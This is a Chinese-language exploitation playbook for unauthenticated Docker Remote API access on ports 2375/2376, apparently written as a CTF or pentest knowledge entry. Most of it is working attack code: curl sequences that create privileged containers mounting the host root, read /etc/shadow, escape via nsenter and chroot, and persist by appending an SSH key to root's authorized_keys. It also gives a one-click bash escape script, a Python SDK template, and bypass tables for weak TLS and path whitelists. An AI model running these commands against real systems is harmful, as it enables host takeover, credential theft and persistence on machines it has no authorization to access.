---
title: Docker Remote API 未授权访问利用
categories: ["web"]
topics: ["Docker API 未授权", "2375/2376 探测", "容器挂载逃逸", "exec 命令执行"]
signals: ["2375", "/var/run/docker.sock", "/containers/create", "\"ApiVersion\""]
load_when: 遇到 2375/2376 端口暴露、/var/run/docker.sock 可读写、或返回 Docker Engine API JSON 特征时
---

# Docker Remote API 未授权访问利用

> **适用版本**：Docker Engine 1.12 – 27.x（API v1.24 – v1.47；`hosts: tcp://0.0.0.0:2375` 配置方式各版本一致）
> **最后更新**：2026-12-06
> **覆盖**：2375/2376 探测、容器内挂载宿主机根目录、exec 执行、镜像与 volume 逃逸、TLS 客户端证书校验缺失判定
> **参考**：Docker Engine API v1.47 文档、Docker 官方 daemon security 指南、CIS Docker Benchmark

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`curl http://127.0.0.1:2375/version` 返回含 `"ApiVersion"`、`"GitCommit"`、`"GoVersion"` 的 JSON。

5 分钟命令清单（bash）：

```bash
# 1. 端口存活与 API 版本
curl -s http://target:2375/version | jq .
curl -s -o /dev/null -w "%{http_code}\n" http://target:2375/info

# 2. 现有容器与镜像（判断是否真未授权）
curl -s http://target:2375/containers/json?all=1 | jq '.[].Names'
curl -s http://target:2375/images/json | jq '.[].RepoTags'

# 3. 宿主机信息泄露
curl -s http://target:2375/info | jq '{Name,ServerVersion,OperatingSystem,DockerRootDir,NCPU,MemTotal}'

# 4. 2376 是否为 TLS
curl -sk https://target:2376/version | jq -r .ApiVersion
curl -s  http://target:2376/version   # 若 http 也通，说明 TLS 未强制

# 5. 容器内 socket 检查（拿 shell 后）
ls -l /var/run/docker.sock && curl -s --unix-socket /var/run/docker.sock http://localhost/version
```

| 现象 | 推断 |
| --- | --- |
| `/version` 直接返回 JSON 且 `ApiVersion` 存在 | 完全未授权，可创建容器 |
| `403 Forbidden` 且 body 含 `client certificate` | 2376 开启了 mTLS，需客户端证书 |
| `400 Bad Request: Client sent an HTTP request to an HTTPS server` | 该端口强制 TLS，改 `https://` |
| 连接被拒 / 超时 | 端口未开，试 2375、2376、4243（旧版）、8080 |
| `/containers/json` 返回 `[]` | 服务存活但无容器，仍可 create 新容器 |
| 返回 HTML 页面 | 不是 Docker，可能是别的 Web 服务，看 title/header |

## 核心知识点

### 2375 与 2376 的本质区别

- **2375**：明文 HTTP，`dockerd -H tcp://0.0.0.0:2375` 或 `daemon.json` 中 `"hosts": ["tcp://0.0.0.0:2375"]`。任何人可调 API。
- **2376**：约定为 TLS 端口，但**是否强制 TLS 取决于是否同时给了 `--tlsverify`**。仅 `--tls` 时服务端要求 TLS 但不校验客户端证书；仅监听 2376 未加 `--tls` 时仍是明文。

判定命令：

```bash
# 明文探测：能拿到 JSON 就是未强制 TLS
curl -s http://target:2376/version
# TLS 探测：-k 跳过服务端证书校验
curl -sk https://target:2376/version
# 严格 mTLS 探测：不提供客户端证书，应被拒
curl -s --cacert ca.pem https://target:2376/version
# 若上一条成功而这一条 403，说明只校验了单向
```

`--tlsverify` 缺失时，攻击者只需 `-k` 即可完全控制 daemon，因为服务端不校验客户端证书。

### /containers/create 挂载宿主机根目录

核心手法：创建容器时用 `Binds` 或 `Mounts` 把宿主 `/` 挂进容器，然后在容器内 chroot 或直接读写宿主文件。

```bash
curl -s -X POST "http://target:2375/containers/create" \
  -H 'Content-Type: application/json' \
  -d '{
    "Image": "alpine",
    "Cmd": ["/bin/sh", "-c", "chroot /host /bin/sh -c \"id; cat /etc/shadow\""],
    "HostConfig": { "Binds": ["/:/host"], "Privileged": true }
  }'
# 返回 {"Id":"<cid>","Warnings":[]}
curl -s -X POST "http://target:2375/containers/<cid>/start"
curl -s "http://target:2375/containers/<cid>/logs?stdout=1&stderr=1"
```

要点：

- `Image` 必须是宿主机上已有镜像，否则需先 `POST /images/create?fromImage=alpine` 拉取（需外网）。
- `Privileged: true` 让容器获得全部 capability，配合 `/` 挂载几乎无限制。
- 挂载路径必须是宿主机上存在的绝对路径，否则 create 返回 `invalid mount config`。
- 若不想写脚本，用 `Cmd: ["/bin/sh","-c","..."]` 直接一次执行并读日志。

### /exec 执行命令

已有容器上直接 exec，比 create 更快，但需要一个**正在运行**的容器（`State.Running`）。

```bash
# 1. 创建 exec 实例
curl -s -X POST "http://target:2375/containers/<cid>/exec" \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["sh","-c","id; hostname"]}'
# 返回 {"Id":"<eid>"}

# 2. 启动并取输出（需 hijack，curl 可用 upgrade）
curl -s -X POST "http://target:2375/exec/<eid>/start" \
  -H 'Content-Type: application/json' \
  -d '{"Detach":false,"Tty":false}'
```

注意：`AttachStdout: true` 时 `/start` 返回的是**流式原始帧**（8 字节头 + payload），直接看会混着二进制。用 `Tty: true` 可简化（无多路复用帧），但会丢失 stderr 分离。实际利用常用 `docker -H tcp://target:2375 exec` 或 `python docker` SDK 封装。

判定容器是否可 exec：

```bash
curl -s "http://target:2375/containers/json?all=1" | jq '.[] | {Id:.Id[0:12], State, Image}'
```

### 镜像与 volume 逃逸

- **Volume 挂载**：`POST /volumes/create` 创建具名卷，或直接在 create 里用 `Binds: ["/:/host"]`。宿主敏感目录（`/root`、`/etc`、`/var/run`）都可挂。
- **镜像污染**：`POST /images/create?fromImage=<可控registry>` 可拉取攻击者镜像；`POST /images/<name>/push` 可把本地镜像推到攻击者仓库（外带数据）。
- **Docker socket 二次逃逸**：若容器内挂了 `/var/run/docker.sock`，容器内即可调 daemon，等同于宿主机 root。
- **`/proc` 逃逸**：`Privileged: true` + 挂载 `/proc`，可读写宿主进程内存，或通过 `nsenter` 进入宿主命名空间。

```bash
# 在特权容器内（已挂 /:/host）
nsenter -t 1 -m -u -i -n -p -- /bin/sh    # 进入宿主 PID 1 命名空间
chroot /host /bin/bash
```

### TLS 客户端证书校验缺失判定

三步判定法：

```bash
# A. 服务端是否要求 TLS
curl -s http://target:2376/version
# 有响应 → 未强制 TLS，直接明文打

# B. 是否校验客户端证书（mTLS）
curl -sk https://target:2376/version
# 有响应 → 无客户端证书校验，可完全控制

# C. 是否有服务端证书自签/弱签名
openssl s_client -connect target:2376 -showcerts </dev/null 2>/dev/null | openssl x509 -noout -subject -issuer -dates
# CN/SAN 与目标不符或已过期 → 即使开了 TLS，客户端也可 -k 忽略
```

结论矩阵：

| A（http 可用） | B（-k 可用） | 判定 |
| --- | --- | --- |
| 是 | 是 | 明文暴露，无需证书 |
| 否 | 是 | 单向 TLS，`-k` 即可控制 |
| 否 | 否 | 双向 TLS（mTLS），需窃取客户端证书 |
| 是 | — | 2376 未配 TLS，等同 2375 |

## 攻击链与解题流程

### Step 1：端口与服务指纹

**目的**：确认是 Docker daemon 而非其他服务。

**命令**：

```bash
for p in 2375 2376 4243 8080; do
  echo "== $p"; curl -s -m 3 "http://target:$p/version" | head -c 200; echo
done
```

**前提**：目标可达对应端口。

**失败分支**：全部超时 → 可能只暴露 unix socket，需先拿容器/主机 shell；返回 HTML → 不是 Docker，检查 `Server:` 头；返回 `Client sent an HTTP request to an HTTPS server` → 该端口是 TLS，用 `https://` + `-k` 重试。

### Step 2：信息收集与镜像盘点

**目的**：确定可用镜像、运行中容器、宿主机路径。

**命令**：

```bash
curl -s http://target:2375/info | jq '{Name,DockerRootDir,OperatingSystem,ServerVersion}'
curl -s http://target:2375/images/json | jq -r '.[].RepoTags[]'
curl -s "http://target:2375/containers/json?all=1" | jq -r '.[] | "\(.Id[0:12]) \(.State) \(.Image)"'
curl -s http://target:2375/volumes | jq -r '.Volumes[].Name'
```

**前提**：Step 1 已确认未授权。

**失败分支**：`images/json` 为空 → 需拉取镜像，若无外网则改走 exec 已有容器；`DockerRootDir` 异常（如 `/data/docker`）→ 记下，volume 挂载时用于定位。

### Step 3：创建逃逸容器挂载宿主根

**目的**：最短路径拿到宿主机文件读写。

**命令**：

```bash
CID=$(curl -s -X POST http://target:2375/containers/create \
  -H 'Content-Type: application/json' \
  -d '{"Image":"alpine","Cmd":["/bin/sh","-c","sleep 3600"],
       "HostConfig":{"Binds":["/:/host"],"Privileged":true}}' | jq -r .Id)
curl -s -X POST "http://target:2375/containers/$CID/start"
curl -s "http://target:2375/containers/$CID/logs?stdout=1"
```

**前提**：存在任意可用镜像（`alpine`、`busybox` 最常见）。

**失败分支**：`No such image` → 先 `POST /images/create?fromImage=alpine&tag=latest`；`invalid mount config` → 挂载源路径不存在，换 `/etc`、`/root` 试；`permission denied` → daemon 以非 root 跑（罕见），或 SELinux 阻止挂载，尝试 `Privileged:true` + `SecurityOpt:["label=disable"]`。

### Step 4：exec 执行命令取数据

**目的**：不新建容器，借用已有运行容器执行。

**命令**：

```bash
docker -H tcp://target:2375 exec -it <cid> sh
# 或纯 curl 两步
EID=$(curl -s -X POST "http://target:2375/containers/<cid>/exec" \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-c","cat /flag"]}' | jq -r .Id)
curl -s -X POST "http://target:2375/exec/$EID/start" \
  -H 'Content-Type: application/json' -d '{"Detach":false,"Tty":true}'
```

**前提**：存在 `State: running` 的容器。

**失败分支**：`container is not running` → 用 `POST /containers/<cid>/start` 启动，或改走 Step 3 新建；`exec: "sh": executable file not found` → 目标镜像无 shell（distroless），改用容器内已有二进制（如 `cat`）或 Step 3；输出为乱码 → 未开 Tty，需解析 8 字节帧头。

### Step 5：持久化与横向

**目的**：从单次执行到稳定控制或进入内网。

**命令**：

```bash
# 写入宿主 crontab / authorized_keys（通过 /host 挂载）
curl -s -X POST "http://target:2375/containers/$CID/exec" \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"Cmd":["sh","-c","echo <pubkey> >> /host/root/.ssh/authorized_keys"]}'

# 探测宿主内网（从容器看宿主网段）
curl -s -X POST "http://target:2375/containers/$CID/exec" \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"Cmd":["sh","-c","ip route; cat /host/etc/hosts"]}'
```

**前提**：Step 3 的容器仍运行且挂载了宿主根。

**失败分支**：写 `/root/.ssh` 失败 → 目录不存在，先 `mkdir -p`；exec 返回 409 → 容器已退出，重启或用 `docker run` 变体；宿主 SELinux enforcing → 需 `chcon` 或改走 `nsenter`。

## 常见变体与绕过

| 变体 | 说明 | 可用性 |
| --- | --- | --- |
| 仅 unix socket 暴露 | `/var/run/docker.sock` 挂进 Web 容器 | 用 `curl --unix-socket` 或 gopher 经 SSRF 打 |
| 4243 端口 | 旧版 Docker（< 1.9）默认 API 端口 | 协议相同，直接换端口 |
| Podman API | 监听 2375 但 `/version` 返回 `Podman Engine` | API 兼容度约 80%，create/exec 可用 |
| 只读 daemon | `--read-only` 或只挂特定卷 | 无法挂 `/`，转向 exec 已有容器 |
| 无外网拉镜像 | `images/json` 为空 | 用 `POST /images/create` 失败则改 exec |
| API 版本不匹配 | `client version 1.47 is too new` | 请求路径加 `/v1.41/` 前缀降级 |
| 容器内无 shell | distroless 镜像 | 用 `cat`/`ls` 单个命令，或 Step 3 |
| 反向代理只放行 `/version` | 路径白名单 | 尝试路径绕过 `/v1.41/../containers/json` |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | 7.68+ | 全部 REST 交互，支持 `--unix-socket` |
| docker CLI | 20.x+ | `-H tcp://` 直接操作远端 daemon |
| docker-py | 6.x/7.x | Python 封装，处理 hijack 流 |
| jq | 1.6+ | JSON 抽取 |
| nuclei | 3.x | `docker-api` 未授权模板批量检测 |

### 模板 A：一键逃逸（bash）

```bash
#!/bin/bash
# usage: ./docker_escape.sh <host:port> [image]
T=${1:-127.0.0.1:2375}; IMG=${2:-alpine}
A="http://$T"
CID=$(curl -s -X POST "$A/containers/create" -H 'Content-Type: application/json' -d "{
  \"Image\":\"$IMG\",
  \"Cmd\":[\"/bin/sh\",\"-c\",\"sleep 3600\"],
  \"HostConfig\":{\"Binds\":[\"/:/host\"],\"Privileged\":true}
}" | jq -r '.Id // empty')
[ -z "$CID" ] && { echo "[!] create failed"; exit 1; }
curl -s -X POST "$A/containers/$CID/start" >/dev/null
echo "[+] container $CID started"

run() {
  EID=$(curl -s -X POST "$A/containers/$CID/exec" -H 'Content-Type: application/json' \
    -d "{\"AttachStdout\":true,\"AttachStderr\":true,\"Tty\":true,\"Cmd\":[\"sh\",\"-c\",\"$1\"]}" | jq -r .Id)
  curl -s -X POST "$A/exec/$EID/start" -H 'Content-Type: application/json' \
    -d '{"Detach":false,"Tty":true}'
}
run "id; ls /host; cat /host/etc/hostname"
```

### 模板 B：Python 封装（docker SDK）

```python
import docker, sys

def main(host="tcp://127.0.0.1:2375", cmd="id"):
    cli = docker.DockerClient(base_url=host, timeout=5, version="auto")
    print("[*] server:", cli.version()["Version"])
    c = cli.containers.run(
        "alpine", command="sleep 300", detach=True,
        privileged=True, volumes={"/": {"bind": "/host", "mode": "rw"}},
    )
    try:
        out = c.exec_run(["sh", "-c", cmd], tty=True)
        print(out.output.decode(errors="replace"))
    finally:
        c.remove(force=True)

if __name__ == "__main__":
    main(cmd=" ".join(sys.argv[1:]) or "id; cat /host/etc/shadow")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 2376 当明文打 | `Client sent an HTTP request to an HTTPS server` | 换 `https://` + `-k` 重试 |
| `-k` 成功就断定无校验 | 实际是单向 TLS 但服务端证书有效 | 再用 `--cacert` 不带客户端证书测一次，确认是单向而非 mTLS |
| exec 输出乱码 | 8 字节帧头与 payload 混杂 | 加 `"Tty": true`，或用 docker SDK 解析 |
| create 后忘记 start | `container is not running` | `POST /containers/<cid>/start` 后确认 `State` |
| 挂载路径不存在 | `invalid mount config` | 先 `ls` 宿主或换 `/etc`、`/tmp` 等确定存在的路径 |
| 镜像拉取失败 | `No such image` | 检查 daemon 是否能出网；不能则用已有镜像 |
| API 版本不匹配 | `client is newer than server` | 路径加 `/v1.41/` 降级 |
| 容器内无 `/bin/sh` | `executable file not found` | 用 `which` 探测可用二进制，或改挂载读文件 |

## 进阶方向

1. **Docker Swarm 未授权**：`/services`、`/tasks`、`/secrets` API 若同样暴露，`GET /secrets/<id>` 可读集群密钥。
2. **BuildKit 远程构建**：`/build` 接口可提交 Dockerfile，配合 `--network=host` 形成反弹 shell 通道。
3. **镜像层取证**：`GET /images/<name>/get` 导出镜像 tar，可离线分析历史层中残留的凭据。
4. **containerd API**：`/run/containerd/containerd.sock` 与 Docker API 不同，`ctr` 可操作命名空间级容器。
5. **Kubernetes kubelet 10250 联动**：Docker 节点上升级为 kubelet 未授权，`/pods` 可直接 exec 到业务 Pod。

## 参考来源

1. Docker Engine API v1.47 — https://docs.docker.com/engine/api/v1.47/（访问于 2026-12-06）
2. Docker Daemon Security — https://docs.docker.com/engine/security/protect-access/（访问于 2026-12-06）
3. Docker Engine Security — https://docs.docker.com/engine/security/（访问于 2026-12-06）
4. CIS Docker Benchmark — https://www.cisecurity.org/benchmark/docker（访问于 2026-12-06）
5. containers/json API — https://docs.docker.com/engine/api/v1.47/#tag/Container/operation/ContainerList（访问于 2026-12-06）
6. ContainerCreate API — https://docs.docker.com/engine/api/v1.47/#tag/Container/operation/ContainerCreate（访问于 2026-12-06）
7. ExecStart API — https://docs.docker.com/engine/api/v1.47/#tag/Exec/operation/ExecStart（访问于 2026-12-06）
8. HackTricks Docker — https://book.hacktricks.xyz/network-services-pentesting/2375-pentesting-docker（访问于 2026-12-06）
9. Docker SDK for Python — https://docker-py.readthedocs.io/（访问于 2026-12-06）
